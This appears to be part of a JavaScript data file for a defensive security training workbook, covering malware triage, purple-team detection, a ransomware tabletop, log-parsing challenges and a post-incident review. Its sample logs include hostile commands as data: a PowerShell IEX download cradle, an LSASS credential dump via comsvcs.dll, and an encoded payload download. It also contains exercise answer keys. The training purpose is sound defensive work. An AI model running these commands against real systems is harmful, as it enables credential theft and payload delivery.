  facts: [["SHA-256", "3f9a…b5c7d (from the IOC report)"], ["Size", "219,136 bytes"], ["Type", "PE32 executable (GUI) Intel 80386"], ["Compile time", "2026-11-28 23:14:02 UTC"], ["Signed", "No"], ["Imphash", "a1b2c3d4e5f60718293a4b5c6d7e8f90"]],
  sections: [[".text", "6.21", "rx"], [".rdata", "4.80", "r"], [".data", "2.10", "rw"], [".rsrc", "7.94", "r"]],
  imports: ["kernel32.dll: CreateMutexA, VirtualAlloc, CreateRemoteThread, WriteProcessMemory", "wininet.dll: InternetOpenA, HttpSendRequestA", "advapi32.dll: RegSetValueExA, OpenSCManagerA"],
  strings: ["cdn-sync-check.example", "/c", "Global\\dfr-mtx-7781", "Software\\Microsoft\\Windows\\CurrentVersion\\Run", "WinUpd", "Mozilla/5.0 (Windows NT 10.0)", "%s\\syncsvc.exe", "300"],
  qs: [["Which section is probably packed/encrypted (highest entropy)?", ".rsrc"], ["What mutex name could you hunt for?", "Global\\dfr-mtx-7781"], ["Which registry value name does it likely use for persistence?", "WinUpd"], ["Which imported API pair suggests process injection? (write: WriteProcessMemory+CreateRemoteThread)", "WriteProcessMemory+CreateRemoteThread"], ["Beacon interval in seconds?", "300"]]
};

/* ---------- Purple team ---------- */
WB.purple = {
  logging: [["sysmon1", "Sysmon 1 (process creation)"], ["sysmon10", "Sysmon 10 (process access)"], ["ps4104", "PowerShell 4104 (script block)"], ["sec4688", "Security 4688 with command line"], ["sysmon3", "Sysmon 3 (network)"], ["sys7045", "System 7045 (service install)"], ["sec4698", "Security 4698 (scheduled task)"]],
  tech: [
    { id: "T1059.001", name: "Encoded PowerShell download", logs: [["sysmon1", "Sysmon 1: powershell.exe -enc … (parent cmd.exe)"], ["sec4688", "4688: powershell.exe -enc …"], ["ps4104", "4104: IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.94/a')"], ["sysmon3", "Sysmon 3: powershell.exe → 203.0.113.94:80"]] },
    { id: "T1053.005", name: "Scheduled task persistence", logs: [["sec4698", "4698: Task \\Microsoft\\Windows\\SyncCheck created, action C:\\ProgramData\\syncsvc\\syncsvc.exe"], ["sysmon1", "Sysmon 1: schtasks.exe /create /tn SyncCheck …"], ["sec4688", "4688: schtasks.exe /create …"]] },
    { id: "T1003.001", name: "LSASS dump with comsvcs", logs: [["sysmon10", "Sysmon 10: rundll32.exe → lsass.exe GrantedAccess 0x1410"], ["sysmon1", "Sysmon 1: rundll32.exe comsvcs.dll, MiniDump 712 l.dmp full"], ["sec4688", "4688: rundll32.exe comsvcs.dll, MiniDump …"]] },
    { id: "T1569.002", name: "PsExec-style remote service", logs: [["sys7045", "7045: Service PSEXESVC installed, %SystemRoot%\\PSEXESVC.exe"], ["sysmon1", "Sysmon 1: PSEXESVC.exe → cmd.exe"]] }
  ]
};

/* ---------- Tabletop exercise ---------- */
WB.tabletop = {
  title: "Tabletop: 'Payroll will not run'",
  roles: "IR lead · IT Ops · CISO · Legal/DPO · HR · PR · Finance owner",
  injects: [
    ["T+0 (Mon 13:30)", "Finance reports payroll files on FS-FIN-01 renamed to .lockd. Payroll runs at 14:00.", "Who declares the incident? What is the first containment step, and who approves taking FS-FIN-01 offline?", "IR lead declares; IT Ops isolates FS-FIN-01 with Finance owner informed (pre-approved for critical incidents). Payroll fallback plan is triggered."],
    ["T+30 min", "EDR shows the same account touching FS-02. Backups last ran Sunday 23:00.", "What do you check about backups before promising anything?", "Integrity and isolation of backups (immutable/locked?), last good point, restore time estimate — test a restore of a sample first."],
    ["T+2 h", "A ransom note gives 72 hours and claims 40 GB of HR data was stolen.", "Is this now a personal-data breach? What clock starts and who owns the notification?", "Verify the exfil claim (CASB/proxy/flows). If personal data likely affected, the DPO assesses risk; GDPR Art. 33 notification to the authority without undue delay, within 72 h of awareness where feasible."],
    ["T+6 h", "A journalist calls HR asking about 'the hack'.", "Who speaks, and what is said?", "Calls route to PR; use the approved holding statement; no attribution or numbers until verified."],
    ["T+3 days", "Systems restored. CEO asks 'what do we change?'", "Name three root causes and three owned, dated actions.", "e.g. service account in Domain Admins, no egress control for servers, no MFA on VPN admin — each with owner + date."]
  ]
};

/* ---------- Scripting challenges (flag answers) ---------- */
WB.scripts = [
  { t: "Count failed SSH logons per source IP and give the top source.", log: "Dec  7 02:10:01 web01 sshd[811]: Failed password for root from 203.0.113.5 port 4422 ssh2\nDec  7 02:10:03 web01 sshd[811]: Failed password for root from 203.0.113.5 port 4423 ssh2\nDec  7 02:10:05 web01 sshd[812]: Failed password for admin from 198.51.100.9 port 5100 ssh2\nDec  7 02:10:07 web01 sshd[811]: Failed password for root from 203.0.113.5 port 4424 ssh2\nDec  7 02:11:00 web01 sshd[820]: Accepted password for deploy from 10.40.9.12 port 6000 ssh2\nDec  7 02:11:02 web01 sshd[821]: Failed password for test from 198.51.100.9 port 5101 ssh2", flag: "203.0.113.5",
    py: "import re, collections\nc = collections.Counter(re.findall(r'Failed password .* from (\\S+)', open('auth.log').read()))\nprint(c.most_common(1))",
    ps: "Select-String -Path auth.log -Pattern 'Failed password .* from (\\S+)' | % { $_.Matches[0].Groups[1].Value } | Group-Object | Sort Count -Desc | Select -First 1" },
  { t: "From this proxy CSV, which host sent the most bytes to a single external domain?", log: "time,host,domain,bytes_out\n01:00,FS-FIN-01,files-share.example,1200000000\n01:05,FIN-WS-05,intranet.delta.example,4000\n01:10,FS-FIN-01,files-share.example,1800000000\n01:15,OPS-WS-12,cdn-sync-check.example,612\n01:20,FIN-WS-05,teams.office.example,90000", flag: "FS-FIN-01",
    py: "import csv, collections\nt = collections.Counter()\nfor r in csv.DictReader(open('proxy.csv')): t[(r['host'], r['domain'])] += int(r['bytes_out'])\nprint(t.most_common(1))",
    ps: "Import-Csv proxy.csv | Group-Object host,domain | % { [pscustomobject]@{K=$_.Name; B=($_.Group | Measure bytes_out -Sum).Sum} } | Sort B -Desc | Select -First 1" },
  { t: "Decode this PowerShell -enc value and give the IP it downloads from.", log: "SQBXAFIAIABoAHQAdABwADoALwAvADEAOQA4AC4ANQAxAC4AMQAwADAALgA2ADEALwB1AC4AZQB4AGUA", flag: "198.51.100.61",
    py: "import base64\nprint(base64.b64decode('SQBXAFIA…').decode('utf-16-le'))",
    ps: "[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('SQBXAFIA…'))" }
];

/* ---------- Post-incident review ---------- */
WB.pir = {
  fields: [["summary", "What happened (3–5 sentences, plain language)"], ["root", "Root causes (not symptoms)"], ["well", "What went well"], ["gaps", "What slowed us down"], ["actions", "Actions — each with owner and date"], ["detect", "Detections to add or tune"]],
  rubric: ["Root causes are causes (e.g. 'macros from internet allowed'), not symptoms ('user clicked')", "Every action has an owner and a date", "At least one detection improvement", "Timeline gaps (e.g. isolation delay) are named honestly, without blame", "Customer/regulatory obligations are covered"]
};
